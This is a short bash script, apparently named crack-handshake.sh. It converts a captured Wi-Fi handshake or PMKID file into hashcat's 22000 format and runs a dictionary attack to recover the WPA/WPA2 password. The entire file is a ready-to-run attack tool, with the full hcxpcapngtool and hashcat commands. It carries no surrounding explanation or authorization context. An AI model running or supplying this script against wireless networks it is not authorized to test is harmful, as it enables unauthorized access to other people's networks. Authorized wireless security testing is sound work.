#!/usr/bin/env bash
# Converts a .cap to hashcat's 22000 format (if needed) and runs a
# wordlist attack against it. Same hash mode covers both full WPA/WPA2
# handshakes and PMKID-only captures.
# Usage: crack-handshake.sh <capture.cap|capture.hc22000> <wordlist>
set -euo pipefail

cap="$1"; wordlist="$2"
hcfile="${cap%.*}.hc22000"

if [[ "$cap" == *.cap ]]; then
  hcxpcapngtool -o "$hcfile" "$cap"
else
  hcfile="$cap"
fi

hashcat -m 22000 -a 0 "$hcfile" "$wordlist" --force
